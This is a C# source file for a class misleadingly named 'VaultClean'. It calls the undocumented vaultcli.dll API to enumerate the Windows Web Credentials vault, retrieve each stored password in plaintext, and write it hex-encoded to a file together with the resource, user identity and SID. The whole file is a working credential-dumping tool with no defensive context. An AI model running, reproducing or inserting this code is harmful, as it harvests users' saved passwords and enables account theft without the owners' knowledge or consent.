using System;
using System.Runtime.InteropServices;
using System.Text;
using System.IO;
public class VaultClean {
  [DllImport("vaultcli.dll")] static extern int VaultOpenVault(ref Guid guid, uint flags, out IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultCloseVault(ref IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultEnumerateItems(IntPtr h, int flags, out int count, out IntPtr items);
  [DllImport("vaultcli.dll", CharSet=CharSet.Unicode, EntryPoint="VaultGetItem")] static extern int VaultGetItemStrSid(IntPtr h, ref Guid schemaId, IntPtr pResource, IntPtr pIdentity, string pszPackageSid, IntPtr hwnd, uint dwFlags, ref IntPtr item);
  [DllImport("vaultcli.dll", CharSet=CharSet.Unicode, EntryPoint="VaultGetItem")] static extern int VaultGetItemPtrSid(IntPtr h, ref Guid schemaId, IntPtr pResource, IntPtr pIdentity, IntPtr pPackageSid, IntPtr hwnd, uint dwFlags, ref IntPtr item);
  [DllImport("vaultcli.dll")] static extern int VaultFree(IntPtr p);
  [DllImport("advapi32.dll", CharSet=CharSet.Unicode)] static extern bool ConvertSidToStringSidW(IntPtr Sid, out IntPtr StringSid);
  [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr hMem);

  static string ReadElemStr(IntPtr e) {
    if (e == IntPtr.Zero) return "";
    IntPtr sp = Marshal.ReadIntPtr(IntPtr.Add(e, 16));
    return sp == IntPtr.Zero ? "" : (Marshal.PtrToStringUni(sp) ?? "");
  }

  public static void Run(string path) {
    File.WriteAllText(path, "");
    Guid vg = new Guid("4BF4C442-9B8A-41A0-B380-DD4A704DDB28");
    IntPtr h;
    VaultOpenVault(ref vg, 0, out h);
    int count; IntPtr items;
    VaultEnumerateItems(h, 512, out count, out items);
    for (int i = 0; i < count; i++) {
      IntPtr cur = IntPtr.Add(items, i * 80);
      Guid schema = (Guid)Marshal.PtrToStructure(cur, typeof(Guid));
      IntPtr pRes = Marshal.ReadIntPtr(cur, 24);
      IntPtr pId = Marshal.ReadIntPtr(cur, 32);
      IntPtr pSidElem = Marshal.ReadIntPtr(cur, 48);
      string sidStr = null;
      if (pSidElem != IntPtr.Zero) {
        IntPtr pSidBin = Marshal.ReadIntPtr(pSidElem, 16);
        if (pSidBin != IntPtr.Zero) {
          IntPtr ss;
          if (ConvertSidToStringSidW(pSidBin, out ss)) { sidStr = Marshal.PtrToStringUni(ss); LocalFree(ss); }
        }
      }
      string res = ReadElemStr(pRes);
      string idn = ReadElemStr(pId);

      IntPtr it1 = IntPtr.Zero;
      int hr1 = VaultGetItemStrSid(h, ref schema, pRes, pId, sidStr, IntPtr.Zero, 0, ref it1);
      string cred1 = "";
      if (hr1 == 0 && it1 != IntPtr.Zero) { cred1 = ReadElemStr(Marshal.ReadIntPtr(it1, 40)); VaultFree(it1); }

      IntPtr it2 = IntPtr.Zero;
      int hr2 = VaultGetItemPtrSid(h, ref schema, pRes, pId, IntPtr.Zero, IntPtr.Zero, 0, ref it2);
      string cred2 = "";
      if (hr2 == 0 && it2 != IntPtr.Zero) { cred2 = ReadElemStr(Marshal.ReadIntPtr(it2, 40)); VaultFree(it2); }

      File.AppendAllText(path, "ITEM " + i + " SID=" + sidStr + "\n  RES=" + res + "\n  ID=" + idn + "\n  StrSid hr=" + hr1.ToString("x8") + " len=" + cred1.Length + " | NullSid hr=" + hr2.ToString("x8") + " len=" + cred2.Length + "\n");
      string best = cred1.Length > 0 ? cred1 : cred2;
      if (best.Length > 0) {
        File.AppendAllText(path, "  CRED_HEX=" + BitConverter.ToString(Encoding.UTF8.GetBytes(best)).Replace("-", "") + "\n");
      }
    }
    VaultCloseVault(ref h);
  }
}
